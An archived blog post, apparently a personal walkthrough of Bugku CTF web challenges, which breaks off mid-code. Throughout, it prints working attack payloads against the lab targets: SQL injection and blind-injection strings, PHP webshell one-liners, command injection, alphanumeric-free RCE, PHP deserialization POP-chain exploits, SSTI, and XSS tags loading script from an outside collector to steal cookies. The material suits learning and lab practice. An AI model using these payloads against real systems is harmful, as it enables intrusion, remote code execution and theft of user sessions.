---
title: Bugku Web 刷题记录
author: Tajang
blog_name: Hack Your Heart
blog_url: https://h4cker.zip/
source_url: https://h4cker.zip/2e5f29
published_at: '2025-12-17'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- WEB
summary: 临渊羡鱼，不如退而结网
license: 版权归原作者所有
content_hash: sha256:ebbc9a2c6624abbc33cf29a0bcacb75815210830f4143f9799b59abc36e425bc
---

> **原文标题**：Bugku Web 刷题记录
> **作者 / 博客**：Tajang（[Hack Your Heart](https://h4cker.zip/)）
> **原文链接**：<https://h4cker.zip/2e5f29>
> **发布日期**：2025-12-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

Dec 17, 2025

108 min

中文

[WEB](/tags/web/)

有人提到了bugku的入门难度，所以来做做bugku

顺序是默认的，做的 平台WEB

---

第一页

## 滑稽

网页源代码

## 计算器

网页里面有个`code.js`，打开就有

## alert

HTML 实体解码

## 你必须让他停下

抓一会包，全局搜索flag{就行

## 头等舱

看到头，想到Header，果然有

## GET

`/?what=flag`

## POST

`what=flag`

## source

看到source想到源代码，里面有个tig，可能是git，又说了Linux，我猜git泄露

猜中了，但是没想到居然要git操作，实在不熟

只用githack不能下载.git里的文件，要用`wget -r git路径`才行

翻了半天没什么东西，看别人是这样：

> - **`git reflog`**：不带任何参数时，显示当前分支（HEAD）的引用日志。
> - **`git show`**：不带任何参数时，显示当前分支的最新提交（HEAD）的详细信息。

然后一个个试，在`git show HEAD@{4}`

## 矛盾

`/?num=1a`

## 备份是个好习惯

扫到`flag.php` 和 `index.php.bak`

备份是：

```php
<?php
include_once "flag.php";
ini_set("display_errors", 0);
$str = strstr($_SERVER['REQUEST_URI'], '?');
$str = substr($str,1);
$str = str_replace('key','',$str);
parse_str($str);
echo md5($key1);

echo md5($key2);
if(md5($key1) == md5($key2) && $key1 !== $key2){
    echo $flag."取得flag";
}
?>

```

1. `$str = strstr($_SERVER['REQUEST_URI'], '?');` - 获取URL中?后面的部分
2. `$str = substr($str,1);` - 去掉?号，得到查询字符串
3. `$str = str_replace('key','',$str);` - 将字符串中的’key’替换为空（这一步会破坏原始参数名）
4. `parse_str($str);` - 将查询字符串解析为变量

例如`?key1=abc&key2=def`处理后变成`1=abc&2=def`

自然想到双写绕过，和传入数组

```
/?kekeyy1[]=2&kekeyy2[]=1
```

## 变量1

看到题目名我就猜到是环境变量了，代码里还有变量覆盖

所以`/?args=GLOBALS`

## 本地管理员

提示已经够多了，admin，密码在源码里，XFF

## game1

看源码一眼看到了一个编辑Get请求的，但是一直错

看了评论才知道，Base64编码是题目改版的，在F12的Console里面写，Base64.encode(分数);就能得到题目的编码

最终payload：

```
/score.php?score=9999999999&ip=123.153.213.109&sign=zMOTk5OTk5OTk5OQ====
```

## 源代码

好奇葩的题，源码里面是js，定义的时候是编码的，自己又解码，执行，源码如下：

```js
var p1 = '%66%75%6e%63%74%69%6f%6e%20%63%68%65%63%6b%53%75%62%6d%69%74%28%29%7b%76%61%72%20%61%3d%64%6f%63%75%6d%65%6e%74%2e%67%65%74%45%6c%65%6d%65%6e%74%42%79%49%64%28%22%70%61%73%73%77%6f%72%64%22%29%3b%69%66%28%22%75%6e%64%65%66%69%6e%65%64%22%21%3d%74%79%70%65%6f%66%20%61%29%7b%69%66%28%22%36%37%64%37%30%39%62%32%62';
var p2 = '%61%61%36%34%38%63%66%36%65%38%37%61%37%31%31%34%66%31%22%3d%3d%61%2e%76%61%6c%75%65%29%72%65%74%75%72%6e%21%30%3b%61%6c%65%72%74%28%22%45%72%72%6f%72%22%29%3b%61%2e%66%6f%63%75%73%28%29%3b%72%65%74%75%72%6e%21%31%7d%7d%64%6f%63%75%6d%65%6e%74%2e%67%65%74%45%6c%65%6d%65%6e%74%42%79%49%64%28%22%6c%65%76%65%6c%51%75%65%73%74%22%29%2e%6f%6e%73%75%62%6d%69%74%3d%63%68%65%63%6b%53%75%62%6d%69%74%3b';
eval(unescape(p1) + unescape('%35%34%61%61%32' + p2));
```

把eval改成console.log就能打印里面的拼接，打印后格式化一下是：

```js
function checkSubmit() {
    var a = document.getElementById("password");
    if ("undefined" != typeof a) {
        if ("67d709b2b54aa2aa648cf6e87a7114f1" == a.value)
            return !0;
        alert("Error");
        a.focus();
        return !1
    }
}
document.getElementById("levelQuest").onsubmit = checkSubmit;
```

获取id为password的元素，a要存在，值等于那个字符串，就返回!0

然后编辑源码，把那个input输入框复制一个在后面，把id改成password就行

随后输入那个值点提交，就有flag了

虽然做出来了，但印象中那么多年就遇到过一次需要自己改html的。

## 网站被黑

扫备份，shell.php

爆破密码，hack

## bp

题目真怪

爆破的返回长度一样的，里面的js逻辑是等于那个预设的code，那个code是后台生成的，所以需要知道触发的code是啥，否则正确密码你也看不出来

bp可以用那个grep matching,点击flag什么东西的标注一下，所有错误密码都是2次出现此词条，但是有一个密码是zxc123，他只出现了1次，返回包里的code是hacker1000，访问一下就有flag

## 好像需要密码

10000-99999爆破

我这里是12468

## shell

给的描述是：

```php
$poc="a#s#s#e#r#t"; $poc_1=explode("#",$poc); $poc_2=$poc_1[0].$poc_1[1].$poc_1[2].$poc_1[3].$poc_1[4].$poc_1[5]; $poc_2($_GET['s'])
```

这里的poc_1就是数组，poc_2就是把每个元素连起来，就是assert

后面就是执行s，所以

```php
/?s=system('ls');
```

然后读一下flag

## eval

```php
/?hello=system('cat /flag')
```

这里的执行函数貌似在var_dump而非外层的eval

## 需要管理员

robots.txt里有文件

```php
/resusl.php?x=admin
```

---

第二页

## 程序员本地网站

```http
X-Forwarded-For: 127.0.0.1
```

这题三个金币

## 你从哪里来

```http
Referer: http://google.com
```

这题三个金币

## 前女友

```http
/?v1[]=a&v2[]=b&v3[]=c
```

## MD5

以前做过[笔记 ↗](https://h4cker.zip/post/a72d42/#5md5%E6%AF%94%E8%BE%83%E7%BC%BA%E9%99%B7)

> md5弱比较，为0e开头的会被识别为科学记数法，结果均为0，所以只需找两个md5后都为0e开头且0e后面均为数字的值即可。
>
> *不同数据弱相等*
>
> payload: `a=QNKCDZO&b=240610708`
>
> *MD5等于自身*，如`md5($a)==$a`,php弱比较会把0e开头识别为科学计数法，结果均为0，所以此时需要找到一个MD5加密前后都是0e开头的，如`0e215962017`

本题payload：`/?a=0e215962017&b=240610708`

## 各种绕过哟

```http
/?id=margin&uname[]=a

passwd[]=b
```

## 秋名山车神

多刷几次能看到让post value

居然要写代码

```python
import requests
import re
s = requests.Session()
one = s.get('http://171.80.2.169:17896/')
rt=one.text
math=re.search("<div>.*</div>", rt)
math=re.search("(?<=>).*?(?==)",math.group())
print(rt)
value=eval(math.group())
print(value)
two = s.post('http://171.80.2.169:17896/', data={
  "value": value
})
print(two.content)
```

要学一下爬虫，我好像python编程不怎么会

## 速度要快

抄的代码：

```python
import requests
import base64
session = requests.Session()
response = session.get("http://171.80.2.169:19916/")
headers = response.headers
flagBase64Str = headers["flag"]
flagStr = base64.b64decode(flagBase64Str)
flagStr = flagStr.decode("utf-8")
flagStr = flagStr.split(": ")[1]
# 一定要在这里写，因为上一步才是把那串英文数字组合的字符串赋予给 flagStr（就是 MzAwNjq3 这个格式内容）
flagStr = base64.b64decode(flagStr)
res = session.post("http://171.80.2.169:19916/", data={"margin": flagStr})
print(res.text)
```

## file_get_contents

extract代码意思是把传入的参数，自动解析成变量名

扫描到flag.txt内容是bugku

所以

```http
/?ac=bugku&fn=flag.txt
```

## Simple SQL injection

万能密码也行

SQLmap一把梭，但我居然没有手动注入出来，我数字型忘了

我傻逼

注出账密后登录就有flag

## 成绩查询

SQLMAP一把梭

## no select

万能密码

`1' or 1=1#`

## login2

又是做过的，没做出来，我忘记了union select新建数据的事

这题返回头给了提示：

```php
$sql="SELECT username,password FROM admin WHERE username='".$username."'";
if (!empty($row) && $row['password']===md5($password)){
}
```

摘出两句代码，这个意思是先查询username和password，然后肯定有个赋值给$row[‘password’]的操作。

第二行代码就是把输入的password与上面查询的password做对比。

这里技巧就是union select查询字符串时，会在结果中插入这两行数据，貌似是别名？

比如执行：

```sql
SELECT CustomerID,Customername FROM Customers where CustomerID='1'
union
select 'admin','password'
```

回显：

| CustomerID | Customername |
| --- | --- |
| 1 | Alfreds Futterkiste |
| admin | password |

如果CustomerID=‘1’里面把1改成任意不存在的数，那么回显结果里只有admin和password

这样的话，此sql语句结果被赋值，就相当于我们自己插入了一条用户名和密码。

系统取出并赋值后，跟我们传入的密码比对。注意插入要md5过的

这里post语句写

```bash
username=' union select 'admin','202cb962ac59075b964b07152d234b70'#--&password=123
```

进去还有个命令注入，写文件就行

```bash
;cat /flag>1.txt
```

## sql注入

有点难，过滤了不少，也学到了新知识点

没写脚本，看了wp就直接输入帐密了

这里过滤了很多东西，比如`, | for | 空格`但常规的函数又没过滤

用length就能判断出数据库名的长度

```sql
a'or(Length(database()))>1#
```

根据一些wp，可以得出有以下payload能判断

```sql
那为什么这些也能判断呢？
SELECT substr((database())from(1)); # security
SELECT mid((database())from(1)); # security
SELECT ascii(mid((database())from(1))); # 115
SELECT substr(reverse(substr((database())from(1)))from(8)); # s
```

在 MySQL 中，SUBSTR()、SUBSTRING() 和 MID() 是同义词。它们的功能完全一样。

以mid为例，标准写法是：`MID(database() FROM 2 FOR 1)='l'`

简写为：`MID(database() ,2,1)='l'`

可是逗号和for都被过滤了，另一种写法`mid(database(),2)`，返回第二个字母往后的字符串，例如blindsql返回lindsql，而逗号被过滤，使用from就行：`mid(database()from(2))`

另一个知识点，ascii函数传入字符串时，只返回第一个字母的ascii，所以

`ascii(mid(database()from(2)))`就能用来逐个判断字母

判断出数据库名是blindsql

由于for被过滤，不能从information_schema查表，需要爆破表名

```sql
a'or(SELECT(id)FROM(blindsql.xxxx))#
```

得admin

爆破列名

```sql
a'or(SELECT(XXXX)FROM(blindsql.admin))#
```

得password

注入密码就是

```sql
a'or((ascii(mid((select(password)from(admin))from(1))))>90)#
```

改造成脚本就行

有个wp，很有意思，居然是通过-0-判断，我没见过

原理是MySQL 类型转换：把一个“字符串”和一个“数字”进行比较时，MySQL 会尝试将字符串**强制转换**为数字，然后再做判断。

- 如果字符串以数字开头：它会截取开头的数字部分进行比较。

  - 例如：‘123USA’ 转换后等于 123。
- 如果字符串不以数字开头：它会被转换成 0。

  - 例如：‘Germany’、‘UK’、‘China’ 转换后统统等于 0。

所以，使用

```sql
select * from Customers where country=0;
```

会查询出所有数据

在这题里面，username注入：`admin'-0-'`

```sql
SLECET * FROM users WHERE username='admin'-0-'' AND password='admin'
```

这样`admin-0`变成0 ，`0-''`变成0 ，那么username=0，基本上所有用户都满足这个条件，那么username为真，密码错误就显示password error

构造那个0就能判断，例如注入：

```sql
a'-((LENGTH(database()))-8)-'
```

数据库名长度为8,8-8为0，就形成了`a'-0-'`,uasername为真

如果是把8改成其他数字，比如7,9分别算出-1和1，都无法匹配上字符串。

太妙了

也可以判断库名

```sql
a'-((ASCII(MID(database()FROM(1))))-98)-'
```

这里不用-98，用大于小于98也可以，条件成立返回1，不成立返回0

## 都过滤了

用上面学到的方法，判断出这个是8位长度的数据名：

```http
uname=admin'-(length(database())-8)-'&passwd=123456
```

实际上猜admin，bugkuctf也行了:)

判断第一位字符

```http
uname=admin'-(ascii((mid(database()from(1))))-98)-'&passwd=123456
```

判断表名，还是要爆破

```http
uname=admin'-(select(0)from(admin))-'&passwd=123456
```

爆破列名

```http
uname=admin'-(select(0)from(admin)where(passwd))-'&passwd=123456
```

我设置where(列名=0)不出结果，where(列名)可以。那就这样爆破吧，存在就显示password error

有个wp用的子查询:

```sql
xxx'-(SELECT(0)FROM(SELECT(列名)FROM(admin))t)-'
```

where被过滤的话可以用，意思是从admin表里查列，如果没有就错了，如果有，则外层有个0输出，这个语句没我的简洁

爆破数据的时候我是这样做的：

```sql
a'-(ascii(select(passwd)from(admin))>4)-'
```

当然这个我没写from，只能判断第一位，我只是测试，这样写是不行的，一直回显username error。因为select语句作子查询的时候，必须是一个**标量子查询**，需要让它被括号包裹，成为子查询才行。

下面就可以判断了

```sql
a'-(ascii((select(passwd)from(admin)))>4)-'
```

逐位判断加个from就行：

```http
uname=a'-(ascii(mid((select(passwd)from(admin))from(1)))>52)-'&passwd=123456
```

脚本来不及写了，盲猜admin / bugkuctf

进去就是命令执行，过滤了空格，{IFS}之类，用bash结构执行

`{ls,/}`、`{cat,/flag}`

## login1

hint说SQL约束攻击，头好痒，记忆缺失了

搜了一下，说是select和insert对带空格的输入处理不一致。

新建用户的时候，系统判断库里有没有这个用户，没有就插入此用户。

用户名写成`admin 1`,select时此用户不存在，然后就插入，但是insert插入时会把空格后面截断掉，插入为`admin`。

我的描述可能不好，看一下这两篇吧：

- [Bugku-CTF之login1(SKCTF) SQL约束攻击 ↗](https://www.cnblogs.com/0yst3r-2046/p/10828752.html)
- [基于约束的SQL攻击 ↗](https://cs-cshi.github.io/cybersecurity/%E5%9F%BA%E4%BA%8E%E7%BA%A6%E6%9D%9F%E7%9A%84SQL%E6%94%BB%E5%87%BB/)

## 留言板

ceye.io、xss.pt还有什么xssaq要么收不到，要么收费。
这里我使用的：https://xss.report/，注册后，去payload拿一个，输入后，稍等10秒就在dashboard收到消息，然后点击右边小爬虫图标，进入消息详情，能看到cookie里面有flag

我的payload

```javascript
<scrIpt src=https://xss.report/c/sequel7924></scriPt>
```

## 留言板1

同上，不过过滤了空格和script，使用`/`替代空格，使用双写绕过

```javascript
<scscrIptrIpt/src=https://xss.report/c/sequel7924></scrscrIptiPt>
```

## 文件包含

LFI

```http
/index.php?file=php://filter/convert.base64-encode/resource=/flag
```

flag位置是猜的，伪协议是hackbar点一下就有，自己不背会忘。

## cookies

url是`/index.php?line=0&filename=a2V5cy50eHQ=`，就是文件base然后读行

写逐行读取index.php，整理如下：

```php
<?php
error_reporting(0);
$file = base64_decode(isset($_GET['filename']) ? $_GET['filename'] : "");
$line = isset($_GET['line']) ? intval($_GET['line']) : 0;
if ($file == '') header("location:index.php?line=&filename=a2V5cy50eHQ=");
$file_list = array(
    '0' => 'keys.txt',
    '1' => 'index.php',
);

if (isset($_COOKIE['margin']) && $_COOKIE['margin'] == 'margin') {
    $file_list[2] = 'keys.php';
}

if (in_array($file, $file_list)) {
    $fa = file($file);
    echo $fa[$line];
}
```

传入margin=margin，然后file传入keys.php就行

payload：

```http
GET /index.php?line=1&filename=a2V5cy5waHA= HTTP/1.1

Cookie: margin=margin
```

注意，响应体是：

```php
<?php $key="flag{3e98dca32cef0d3eef528910cb212313}"; ?>
```

页面看不到，上bp

## never_give_up

网页源代码有提示1p.html，进去看到有个js写入，把变量url解码，base64解码，url解码就能看到了

如下：

```php
if(!$_GET['id'])
{
	header('Location: hello.php?id=1');
	exit();
}
$id=$_GET['id'];
$a=$_GET['a'];
$b=$_GET['b'];
if(stripos($a,'.'))
{
	echo 'no no no no no no no';
	return ;
}
$data = @file_get_contents($a,'r');
if($data=="bugku is a nice plateform!" and $id==0 and strlen($b)>5 and eregi("111".substr($b,0,1),"1114") and substr($b,0,1)!=4)
{
	$flag = "flag{***********}"
}
else
{
	print "never never never give up !!!";
}
```

id=0a可以，a用`data://text/plain,bugku is a nice plateform!`写入。eregi是忽略大小写的正则匹配函数，这里有两种做法，00截断和正则，b为%0012345,这样首字节是空字节，与`111`连接后还是111,能匹配进`1114`。为`.12345`也行，因为`.`匹配任意字符，也能匹配后面的。

payload：

```http
/hello.php?id=0a&a=data://text/plain,bugku%20is%20a%20nice%20plateform!&b=%0012345
```

或

```http
/hello.php?id=0a&a=data://text/plain,bugku%20is%20a%20nice%20plateform!&b=.12345
```

---

第三页

## 文件包含2

网页源码有线索，打开是个上传点，上传一句话木马，后缀改成jpg，mime也改一下，然后`<?php` 和 `?>`被过滤了，这里用script：

```javascript
<script language='php'>@eval($_POST['b']);</script>
```

然后回显路径，再次包含它就能执行命令了，也可以用蚁剑连接。看来是内置.htaccess文件了

## ezbypass

一眼无字母数字字符RCE

payload：

```php
_=system&__=cat+%2Fflag&code=%24_%3D%28_%2F_._%29%5B_%5D%3B%24_%2B%2B%3B%24__%3D%24_.%24_%2B%2B%3B%24_%2B%2B%3B%24_%2B%2B%3B%24_%2B%2B%3B%24__%3D%24__.%24_%3B%24_%2B%2B%3B%24__%3D%24__.%24_%3B%24_%3D_.%24__%3B%24%24_%5B_%5D%28%24%24_%5B__%5D%29%3B
```

现学吧

参考：

- [P神 - 一些不包含数字和字母的webshell ↗](https://www.leavesongs.com/PENETRATION/webshell-without-alphanum.html)
- [X1ongSec - 无字母数字 RCE 的总结 ↗](https://www.qwesec.com/2024/03/noLettersOrNumbersRCE.html)
- [默默提升实验室 - BUGKU-WEB ezbypass ↗](https://blog.csdn.net/qq_36292543/article/details/136623586)

fuzz哪些字符没被过滤：

```php
<?php
for ($i=32;$i<127;$i++){
    if (!preg_match("/[a-zA-Z0-9@#%^&*:{}\-<\?>\"|`~\\\\]/",chr($i))){
        echo chr($i);
    }
}
```

长篇解释不太好放到这里，解释下上面的payload，

`$_=(_/_._)[_];`，`_`做运算时是0,0/0是NAN，做索引时就取到了`N`，后面就是自增之类的了。

最终构造成`$_POST['_']($_POST['__'])`

然后传入`_`和`__`。

还可以`$_=[];$_=@"$_";`，在双引号字符串中，PHP 会解析变量（字符串插值），解析数组时报错返回固定字符串"Array",那个`@`是用来抑制错误的。

## No one knows regex better than me

```php
<?php
error_reporting(0);
$zero = $_REQUEST["zero"];
$first = $_REQUEST["first"];
$second = $zero . $first;
if (preg_match_all("/Yeedo|wants|a|girl|friend|or|a|flag/i", $second)) {
    $key = $second;
    if (preg_match("/\.\.|flag/", $key)) {
        die("Noooood hacker!");
    } else {
        $third = $first;
        if (preg_match("/\\|\056\160\150\x70/i", $third)) {
            $end = substr($third, 5);
            highlight_file(base64_decode($zero) . $end); //maybe flag in flag.php
        }
    }
} else {
    highlight_file(__FILE__);
}
```

`/\\|\056\160\150\x70/i`表示的是，`|.php`字符串

payload：`/?zero=ZmxhZw==&first=girl|.php`

## 字符？正则？

```php
<?php
highlight_file('2.php');
$key='flag{********************************}';
$IM= preg_match("/key.*key.{4,7}key:\/.\/(.*key)[a-z][[:punct:]]/i", trim($_GET["id"]), $match);
if( $IM ){
  die('key is: '.$key);
}
?>
```

太无聊了，评论区都是AI做的，我也是

1. `key` - 匹配字母 “key”；例如
2. `.*` - 匹配任意字符（除换行符）零次或多次
3. `key` - 匹配字母 “key”
4. `.{4,7}` - 匹配任意字符4到7次
5. `key` - 匹配字母 “key”
6. `:\/.\/` - 冒号 + 斜杠 + 任意一个字符 + 斜杠
7. `(.*key)` - 捕获组：匹配任意字符零次或多次，直到"key"
8. `[a-z]` - 匹配一个小写字母
9. `[[:punct:]]` - 匹配一个标点符号字符
10. `/i` - 不区分大小写标志

payload：`/?id=keykeyqqqqkey:/q/keyq!`

## Flask_FileUpload

源码提示了，上传文件会返回结果，前后端都限制了文件类型

但是后缀改成图片就行

我本来上传一个完整的py文件，但是各种报错，内容看起来像直接执行了我的命令，那种完完整整的python flask文件不行

于是改成：

```python
import os

print(os.listdir())
```

出了结果，直接

```python
import os

print(os.system("cat /flag"))
```

## xxx二手交易市场

这个学到了，原来base64的图片，里面自带mime的

注册用户后，上传头像发现都是base格式，去除图片内容后，把图片位置改成一句话，然后base64，顺便把jpeg改成php，这样上传后就是php文件

```http
image=data%3Aimage%2Fphp%3Bbase64%2CPD9waHAgQGV2YWwoJF9QT1NUW19dKTs/Pg==
```

然后就是

```http
_=system("cat /var/www/html/flag");
```

## 文件上传

看了评论才知道

直接上传一句话，上面的`Content-type`里面的`multipart/form-data`要改成`Multipart/form-data`

下面的改成image/jpeg，然后后缀改php4

## getshell

太无聊了，一直base64解码，解得乱死了，一层层。

到最后我var_dump提示：

```powershell
Fatal error: Uncaught Error: Undefined constant "ymlisisisiook" in D:\atmp\dd.php(86) : eval()'d code(1) : eval()'d code:3
```

没解出全部内容，猜这个是一句话密钥，猜对了。

什么权限都没有，蚁剑连上有个插件叫`disable_functions`，可以用，只要把shell的路径改成`.antproxy.php`就行。

然后右键终端就能执行很多命令了

## 点login咋没反应

垃圾题，居然细节藏在css里，有个`/* try ?28064 */`，拼接到url就行

然后源码：

```php
<?php
error_reporting(0);
$KEY='ctf.bugku.com';
include_once("flag.php");
$cookie = $_COOKIE['BUGKU'];
if(isset($_GET['28064'])){
    show_source(__FILE__);
}
elseif (unserialize($cookie) === "$KEY")
{
    echo "$flag";
}
else {
?>
```

本地实验了一下：

```php
<?php
$KEY = "ctf.bugku.com";
var_dump(serialize($KEY));
$_COOKIE["BUGKU"] = "s:13:\"ctf.bugku.com\";";
$cookie = $_COOKIE["BUGKU"];

if (unserialize($cookie) === "$KEY") {
    echo "nb";
}

?>
```

payload：`BUGKU=s:13:"ctf.bugku.com";`

## 兔年大吉2

不难，但是有个地方我没搞出来。导致靶机过期了，亏了5个金币，艹

源码：

```php
<?php
highlight_file(__FILE__);
error_reporting(0);

class Happy{
    private $cmd;
    private $content;

    public function __construct($cmd, $content)
    {
        $this->cmd = $cmd;
        $this->content = $content;
    }

    public function __call($name, $arguments)
    {
        call_user_func($this->cmd, $this->content);
    }

    public function __wakeup()
    {
        die("Wishes can be fulfilled");
    }
}

class Nevv{
    private $happiness;

    public function __invoke()
    {
        return $this->happiness->check();
    }

}

class Rabbit{
    private $aspiration;
    public function __set($name,$val){
        return $this->aspiration->family;
    }
}

class Year{
    public $key;
    public $rabbit;

    public function __construct($key)
    {
        $this->key = $key;
    }

    public function firecrackers()
    {
        return $this->rabbit->wish = "allkill QAQ";
    }

    public function __get($name)
    {
        $name = $this->rabbit;
        $name();
    }

    public function __destruct()
    {
        if ($this->key == "happy new year") {
            $this->firecrackers();
        }else{
            print("Welcome 2023!!!!!");
        }
    }
}

if (isset($_GET['pop'])) {
    $a = unserialize($_GET['pop']);
}else {
    echo "过新年啊~过个吉祥年~";
}
?>
```

序列化不熟，我转载过一篇，但没深学：[PHP 反序列化总结 ↗](https://h4cker.zip/post/9e9b3a/)

这题的错误例子：

```php
$a=new Happy('system',"whoami");//新建Happy对象

$a->eee();//调用Happy中不存在的方法，触发call

echo serialize($a);//序列化
```

看似合理，其实低级错误，这里的`$a`就是个对象，序列化也没有调用eee()的记录。并且反序列化在Year类中，Happy对象怎么可能触发。

思路：

```
flowchart TD
    A(Year:: __destruct) --> B(Year:: firecrackers)
    B --> C(Rabbit:: __set)
    C --> D(Year:: __get)
    D-->E(Nevv:: __invoke)
    E-->F(Happy:: _call)
    F-->G[call_user_func]

```

就是这样，一个个对象包裹另一个才能做到链式反应

我的payload：

```php
<?php
error_reporting(0);

class Happy{
    private $cmd;
    private $content;

    public function __construct()
    {
        $this->cmd = "system";
        $this->content = "cat /flag";
    }
}

class Nevv{
    private $happiness;

    public function __construct($obj)
    {
        $this->happiness=$obj;
    }
}

class Rabbit{
    private $aspiration;
    public function __construct($obj)
    {
        $this->aspiration=$obj;
    }
}

class Year{
    public $key;
    public $rabbit;

    public function __construct($obj)
    {
        $this->rabbit = $obj;
        $this->key="happy new year";
    }
}

$h=new Happy();
$n=new Nevv($h);
$y=new Year($n);
$r=new Rabbit($y);

$y2=new Year($r);
echo urlencode(serialize($y2));

?>
```

注意一定要`urlencode`，否则私有属性的00复制不出来，注意在Happy类的对象数目那里+1，这样才能绕过`__wakeup`，奇怪的是为什么我这个没有+1也可以

最终payload：

```http
O%3A4%3A%22Year%22%3A2%3A%7Bs%3A3%3A%22key%22%3Bs%3A14%3A%22happy+new+year%22%3Bs%3A6%3A%22rabbit%22%3BO%3A6%3A%22Rabbit%22%3A1%3A%7Bs%3A18%3A%22%00Rabbit%00aspiration%22%3BO%3A4%3A%22Year%22%3A2%3A%7Bs%3A3%3A%22key%22%3Bs%3A14%3A%22happy+new+year%22%3Bs%3A6%3A%22rabbit%22%3BO%3A4%3A%22Nevv%22%3A1%3A%7Bs%3A15%3A%22%00Nevv%00happiness%22%3BO%3A5%3A%22Happy%22%3A2%3A%7Bs%3A10%3A%22%00Happy%00cmd%22%3Bs%3A6%3A%22system%22%3Bs%3A14%3A%22%00Happy%00content%22%3Bs%3A9%3A%22cat+%2Fflag%22%3B%7D%7D%7D%7D%7D
```

## unserialize-Noteasy

关键在：`$a("", $b);`，毕竟就一个类，destruct触发就行

这里一眼考察：create_function

exp：

```php
<?php

class Noteasy
{
    private $a;
    private $b;

    public function __construct()
    {
        $this->a="create_function";
        $this->b="}system('c\a\\t /flag'); /*";
    }
}
$a=new Noteasy();
echo urlencode(serialize($a));
```

payload：

```php
O%3A7%3A%22Noteasy%22%3A2%3A%7Bs%3A10%3A%22%00Noteasy%00a%22%3Bs%3A15%3A%22create_function%22%3Bs%3A10%3A%22%00Noteasy%00b%22%3Bs%3A26%3A%22%7Dsystem%28%27c%5Ca%5Ct+%2Fflag%27%29%3B+%2F%2A%22%3B%7D
```

正则过滤了命令，所以用`\`隔开绕过，`$a("", $b);`这种形式基本都是考察create_function，要注意后面的函数体，开头右花括号是为了闭合内部lambda，后面的`/*`是为了注释后续语句。

## Simple_SSTI_2

焚靖一把梭

payload：

```php
/?flag={{(OvO.__eq__.__globals__.sys.modules.os.popen('cat flag')).read()}}
```

## 闪电十六鞭

学到了新知识，这里不需要绕过最后一个sha1，需要在eval里面做文章。

`eval()` 函数的作用是将字符串当作 PHP 代码执行。

我们可以写入代码片，自定义变量之类。也能像SQL注入一样闭合标签。

payload：

```php
$a='fla9';$a{3}='g';?><?=$$a;?>111111111111111111
```

前面两句是构造出`$flag`，`?>`是为了闭合语句。在 PHP 中，一旦遇到 `?>`，后面的内容会被当作普通 HTML 输出，直到遇到新的 PHP 标签。

`<?=$$a;?>` 是 `<?php echo $$a; ?>` 的简写。 `<?=` 不需要括号就能输出变量，绕过了正则。

这个时候已经打印$flag了，但是前面有个长度比对，所以后面补一些字符，将其补充到49个字符。

## 安慰奖

不难，我用的`cp flag.php flag.txt`绕过

```php
/?code=O%3A3%3A%22ctf%22%3A3%3A%7Bs%3A11%3A%22%00%2A%00username%22%3Bs%3A5%3A%22admin%22%3Bs%3A6%3A%22%00%2A%00cmd%22%3Bs%3A20%3A%22cp+flag.php+flag.txt%22%3B%7D
```

也可以用`tac flag.php`来绕过

## decrypt

密码题

```php
<?php
function encrypt($data,$key)
{
    $key = md5('ISCC');
    $x = 0;
    $len = strlen($data);
    $klen = strlen($key);
    for ($i=0; $i < $len; $i++) {
        if ($x == $klen)
        {
            $x = 0;
        }
        $char .= $key[$x];
        $x+=1;
    }
    for ($i=0; $i < $len; $i++) {
        $str .= chr((ord($data[$i]) + ord($char[$i])) % 128);
    }
    return base64_encode($str);
}
?>
```

我的注释，和思路：

```php
<?php
function encrypt($data, $key)
{
    $key = md5('ISCC'); //729623334f0aa2784a1599fd374c120d
    $x = 0;
    $len = strlen($data); //$data长度
    $klen = strlen($key); //32
    $char = '';
    //key的前$len位连起来
    for ($i = 0; $i < $len; $i++) {
        //key用完了，就从头开始
        if ($x == $klen) {
            $x = 0;
        }
        $char .= $key[$x];
        $x += 1;
    }
    // data的每一位ASCII和$char的加起来，模128，转字符
    // 前$len位
    for ($i = 0; $i < $len; $i++) {
        $str .= chr((ord($data[$i]) + ord($char[$i])) % 128);
    }
    return base64_encode($str);
}
//如果$data长度为32,那么$char=$key

function decrypt($C)
{
    $D = base64_decode($C);
    $char = md5('ISCC');
    $len = strlen($D);
    $plain = '';
    $x = 0;
    for ($i = 0; $i < $len; $i++) {
        if ($x == 32) {
            $x = 0;
        }
        $s = ord($D[$i]); //把每个字符转ASCII
        $plain .= chr(($s - ord($char[$x]) + 128) % 128);
        $x += 1;
    }
    echo $plain;
}

decrypt("fR4aHWwuFCYYVydFRxMqHhhCKBseH1dbFygrRxIWJ1UYFhotFjA=");
```

Gemini写的更好：

```php
function decrypt($C)
{
    $D = base64_decode($C);
    $key = md5('ISCC'); // 729623334f0aa2784a1599fd374c120d
    $klen = strlen($key); // 32
    $len = strlen($D);    // 密文长度
    $plain = '';

    for ($i = 0; $i < $len; $i++) {
        // 1. 实现密钥循环逻辑
        $keyChar = $key[$i % $klen];

        // 2. 获取当前密文字符的 ASCII 值
        $s = ord($D[$i]);

        // 3. 还原算法：(密文 - 密钥 + 128) % 128
        // 这样可以确保结果永远落在 0-127 的有效 ASCII 范围内
        $plain .= chr(($s - ord($keyChar) + 128) % 128);
    }

    echo "解密结果: " . $plain;
}

decrypt("fR4aHWwuFCYYVydFRxMqHhhCKBseH1dbFygrRxIWJ1UYFhotFjA=");
```

加密函数的逻辑可以写成数学等式：**$C = (P + K) \pmod{128}$**

我们的目标是从 **$C$** 中求出 **$P$**。根据移项法则：**$P \equiv C - K \pmod{128}$**

在数学上，**$-K$** 在模 128 的世界里，等同于 **$+ (128 - K)$**。所以为了在编程时避免出现负数（因为 ord() 函数处理负数会出问题），我们通常写成：**$P = (C - K + 128) \pmod{128}$**

## Apache Log4j2 RCE

没公网IP，做不了，研究一上午内网穿透，结果没成功

腾讯云有免费使用一个月的云服务器，可以用

我看的这个帖子做的：[ctf bugku Apache Log4j2 RCE解题 ↗](https://blog.csdn.net/YouthBelief/article/details/123345957)

## newphp

远古的记忆被唤醒了

源码：

```php
<?php
// php版本:5.4.44
header("Content-type: text/html; charset=utf-8");
highlight_file(__FILE__);

class evil{
    public $hint;

    public function __construct($hint){
        $this->hint = $hint;
    }

    public function __destruct(){
    if($this->hint==="hint.php")
            @$this->hint = base64_encode(file_get_contents($this->hint));
        var_dump($this->hint);
    }

    function __wakeup() {
        if ($this->hint != "╭(●｀∀´●)╯") {
            //There's a hint in ./hint.php
            $this->hint = "╰(●’◡’●)╮";
        }
    }
}

class User
{
